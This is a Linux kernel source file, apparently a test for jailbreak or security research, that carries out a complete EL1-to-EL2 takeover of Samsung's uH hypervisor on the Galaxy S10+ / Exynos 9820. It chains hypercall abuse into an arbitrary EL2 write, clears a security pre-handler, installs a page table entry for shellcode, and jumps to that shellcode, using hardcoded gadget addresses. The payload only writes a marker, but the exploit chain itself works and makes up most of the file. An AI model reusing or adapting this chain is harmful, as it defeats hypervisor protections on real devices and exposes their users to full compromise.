// SPDX-License-Identifier: GPL-2.0
/*
 * EL2 takeover smoke test for the Galaxy S10+ / Exynos 9820 uH.
 *
 * Built into the minimal initramfs test kernel. About three seconds after
 * late_initcall the workqueue runs this chain:
 *
 *   APP_INIT app 0, cmd 2: seed uH memlist entries
 *   app 30, cmd 0:         arbitrary 8-byte EL2 write (0x870076f4)
 *   app 30, cmd 4:         DSB SY; RET gadget (0x87011984)
 *   app 30, cmd 1:         TLBI ALLE2IS; DSB SY; RET (0x8701198c)
 *   app 30, cmd 8:         jump to EL2-mapped shellcode at 0x87180000
 *
 * The shellcode stores 0x1337133713371337 into the saved x0 slot of the
 * HVC register frame and returns. The HVC stub restores x0 from that slot,
 * so EL1 observes the marker if EL2 code execution really happened.
 *
 * Everything is printed with KERN_EMERG so the logs remain visible on the
 * phone screen with the stock U-Boot bootargs (loglevel=4). The current stage
 * and final result are also exported as "stage result" in /proc/el2test so
 * the minimal initramfs can draw a live colour-bar / progress display.
 */

#include <linux/gfp.h>
#include <linux/init.h>
#include <linux/jiffies.h>
#include <linux/kernel.h>
#include <linux/mm.h>
#include <linux/proc_fs.h>
#include <linux/seq_file.h>
#include <linux/smp.h>
#include <linux/string.h>
#include <linux/workqueue.h>

#include <asm/cacheflush.h>
#include <asm/memory.h>

#define UH_APP_INIT			0xc300c000ULL
#define UH_APP30			0xc300c01eULL
#define UH_APP_INIT_CMD_APPEND		2ULL

#define EL2_WRITE_GADGET		0x870076f4ULL
#define EL2_TLBI_ALLE2			0x8701198cULL
#define EL2_DSB_RET			0x87011984ULL
#define EL2_PREHANDLER			0x870433c8ULL
#define EL2_MEMLIST_DATA		0x87043388ULL

#define EL2_SHELL_VA			0x87180000ULL
#define EL2_PTE_87180000		0x87024c00ULL
#define EL2_PTE_87180000_ORIG		0x40000087180743ULL
#define EL2_PAGE_ATTR_RO_X		0x7c3ULL

#define EL2_MAGIC			0x1337133713371337ULL

/*
 * Status exported through /proc/el2test as "stage result":
 *   stage  0 = waiting for the delayed work to start
 *          1 = start, 2 = memlist seeded, 3 = pre-handler cleared
 *          4 = shellcode page ready, 5 = PTE/TLBI done, 6 = HVC returned
 *          7 = done
 *   result 0 = still running, 1 = PASS, -1 = FAIL
 */
static int el2_test_stage;
static int el2_test_result;

static int el2test_status_show(struct seq_file *m, void *v)
{
	seq_printf(m, "%d %d\n", READ_ONCE(el2_test_stage),
		   READ_ONCE(el2_test_result));
	return 0;
}

/*
 * Use the lower-EL AArch64 HVC immediate zero. We only depend on x0..x4;
 * the uH HVC stub saves and restores all guest registers from its frame.
 */
static noinline u64 el2_hvc(u64 a0, u64 a1, u64 a2, u64 a3, u64 a4)
{
	register u64 x0 asm("x0") = a0;
	register u64 x1 asm("x1") = a1;
	register u64 x2 asm("x2") = a2;
	register u64 x3 asm("x3") = a3;
	register u64 x4 asm("x4") = a4;

	asm volatile("hvc #0"
		     : "+r"(x0), "+r"(x1), "+r"(x2), "+r"(x3), "+r"(x4)
		     :
		     : "memory");
	return x0;
}

static void seed_entry(u64 start, u64 size)
{
	el2_hvc(UH_APP_INIT, UH_APP_INIT_CMD_APPEND, start, size, 0);
}

static void el2_write64(u64 addr, u64 value)
{
	el2_hvc(UH_APP30, 0, 0, addr, value);
}

static void el2_test_workfn(struct work_struct *work)
{
	static const u32 shell_code[] = {
		0xD28266E1,	/* movz x1, #0x1337 */
		0xF2A266E1,	/* movk x1, #0x1337, lsl #16 */
		0xF2C266E1,	/* movk x1, #0x1337, lsl #32 */
		0xF2E266E1,	/* movk x1, #0x1337, lsl #48 */
		0xF9000001,	/* str  x1, [x0] */
		0xD65F03C0,	/* ret */
	};
	unsigned long vaddr;
	phys_addr_t pa;
	u64 pte, ret;

	pr_emerg("EL2TEST: start on CPU%d\n", raw_smp_processor_id());
	WRITE_ONCE(el2_test_stage, 1);

	/*
	 * memlist entry layout is 0x20 bytes. The app 30 dispatcher indexes it
	 * in 8-byte slots, so:
	 *   slot 0 (entry0.start) = write gadget
	 *   slot 1 (entry0.size)  = TLBI function
	 *   slot 4 (entry1.start) = DSB; RET gadget
	 *   slot 8 (entry2.start) = shellcode VA
	 * Six appends grow the capacity from 5 to 10, making slot 8 valid.
	 */
	seed_entry(EL2_WRITE_GADGET, EL2_TLBI_ALLE2);
	seed_entry(EL2_DSB_RET, 1);
	seed_entry(EL2_SHELL_VA, 1);
	seed_entry(0x11111000, 1);
	seed_entry(0x11112000, 1);
	seed_entry(0x11113000, 1);
	pr_emerg("EL2TEST: APP_INIT memlist seed sent (6 entries, cap should be 10)\n");
	WRITE_ONCE(el2_test_stage, 2);

	/* app 30 cmd 0 with command == 0 skips the pre-handler check. */
	el2_write64(EL2_PREHANDLER, 0);
	pr_emerg("EL2TEST: pre-handler slot 0x%llx cleared\n",
		 (unsigned long long)EL2_PREHANDLER);
	WRITE_ONCE(el2_test_stage, 3);

	vaddr = __get_free_page(GFP_KERNEL | __GFP_ZERO);
	if (!vaddr) {
		pr_emerg("EL2TEST: FAIL could not allocate shellcode page\n");
		WRITE_ONCE(el2_test_result, -1);
		WRITE_ONCE(el2_test_stage, 4);
		return;
	}

	memcpy((void *)vaddr, shell_code, sizeof(shell_code));
	flush_icache_range(vaddr, vaddr + PAGE_SIZE);

	pa = virt_to_phys((void *)vaddr);
	pte = ((u64)pa & 0x0000fffffffff000ULL) | EL2_PAGE_ATTR_RO_X;
	pr_emerg("EL2TEST: shellcode page vaddr=%px pa=%pa pte=%016llx\n",
		 (void *)vaddr, &pa, (unsigned long long)pte);
	WRITE_ONCE(el2_test_stage, 4);

	el2_write64(EL2_PTE_87180000, pte);

	/* cmd 4: DSB SY; RET gadget orders the PTE store before TLBI. */
	el2_hvc(UH_APP30, 4, 0, 0, 0);
	/* cmd 1: TLBI ALLE2IS; DSB SY; RET. */
	el2_hvc(UH_APP30, 1, 0, 0, 0);
	pr_emerg("EL2TEST: PTE installed, DSB and TLBI issued; jumping to 0x%llx\n",
		 (unsigned long long)EL2_SHELL_VA);
	WRITE_ONCE(el2_test_stage, 5);

	/* cmd 8: dispatcher br x1 to the EL2 shellcode at 0x87180000. */
	ret = el2_hvc(UH_APP30, 8, 0, 0, 0);
	pr_emerg("EL2TEST: returned from EL2, x0=%016llx (expect %016llx)\n",
		 (unsigned long long)ret, (unsigned long long)EL2_MAGIC);
	WRITE_ONCE(el2_test_stage, 6);
	if (ret == EL2_MAGIC) {
		pr_emerg("EL2TEST: PASS EL2 code execution\n");
		WRITE_ONCE(el2_test_result, 1);
	} else {
		pr_emerg("EL2TEST: FAIL marker mismatch\n");
		WRITE_ONCE(el2_test_result, -1);
	}
	WRITE_ONCE(el2_test_stage, 7);

	/* Put the reserved uH mapping back and drop our temporary mapping. */
	el2_write64(EL2_PTE_87180000, EL2_PTE_87180000_ORIG);
	el2_hvc(UH_APP30, 4, 0, 0, 0);
	el2_hvc(UH_APP30, 1, 0, 0, 0);
	free_page(vaddr);
	pr_emerg("EL2TEST: done; initramfs /init keeps the console open\n");
}

static DECLARE_DELAYED_WORK(el2_test_work, el2_test_workfn);

static int __init el2_test_init(void)
{
	proc_create_single("el2test", 0444, NULL, el2test_status_show);

	/*
	 * The static uH context we use is the CPU0 context; keep the test work
	 * on CPU0. The test bootargs also pass maxcpus=1, so no secondary CPU
	 * is brought up by the mainline kernel at all.
	 */
	schedule_delayed_work_on(0, &el2_test_work, msecs_to_jiffies(3000));
	return 0;
}
late_initcall(el2_test_init);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("EL2 uH takeover smoke test");
